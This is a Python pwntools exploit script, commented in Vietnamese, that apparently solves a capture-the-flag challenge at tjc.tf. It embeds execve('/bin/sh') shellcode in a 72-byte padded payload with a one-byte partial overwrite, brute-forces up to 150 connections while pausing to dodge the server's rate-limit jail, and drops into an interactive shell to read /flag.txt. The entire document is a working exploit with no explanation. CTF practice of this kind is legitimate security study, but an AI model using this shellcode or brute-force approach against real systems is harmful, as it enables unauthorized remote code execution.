from pwn import *
import time
import sys

# Tắt log đỏ của pwntools
context.log_level = 'error'
context.arch = 'amd64'

# Shellcode 27 bytes siêu chuẩn
sc = b"\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"

# Payload: 72 bytes padding + 1 byte \x10
payload = sc.ljust(72, b'\x90') + b'\x10'

HOST = 'tjc.tf' 
PORT = 31373

print(f"[+] Đang tấn công vào {HOST}:{PORT} - Tỉ lệ 1/16")

for i in range(1, 150):
    sys.stdout.write(f"\r[*] Đang thử lần thứ {i}/150...")
    sys.stdout.flush()
    
    try:
        p = remote(HOST, PORT)
        
        # Thêm timeout lớn hơn một chút cho server thật (bị lag mạng)
        p.sendlineafter(b"username: ", b"72", timeout=2)
        p.sendafter(b"with @): ", payload, timeout=2)
        
        # Gửi test shell
        p.sendline(b"echo pwned")
        res = p.recvline(timeout=1.0)
        
        if b"pwned" in res:
            context.log_level = 'info'
            print("[+] Hãy gõ: cat /flag.txt\n")
            p.interactive()
            break
            
        p.close()
        
        # RẤT QUAN TRỌNG: Nghỉ 0.3s để không bị Server Jail khóa IP
        time.sleep(0.3) 
        
    except KeyboardInterrupt:
        print("\n[!] Đã dừng script.")
        break
    except Exception as e:
        # Nếu server từ chối kết nối, in ra để biết mà chờ
        sys.stdout.write(" (Bị server rate-limit, đang nghỉ ngơi 1s...)")
        sys.stdout.flush()
        try:
            p.close()
        except:
            pass
        time.sleep(1)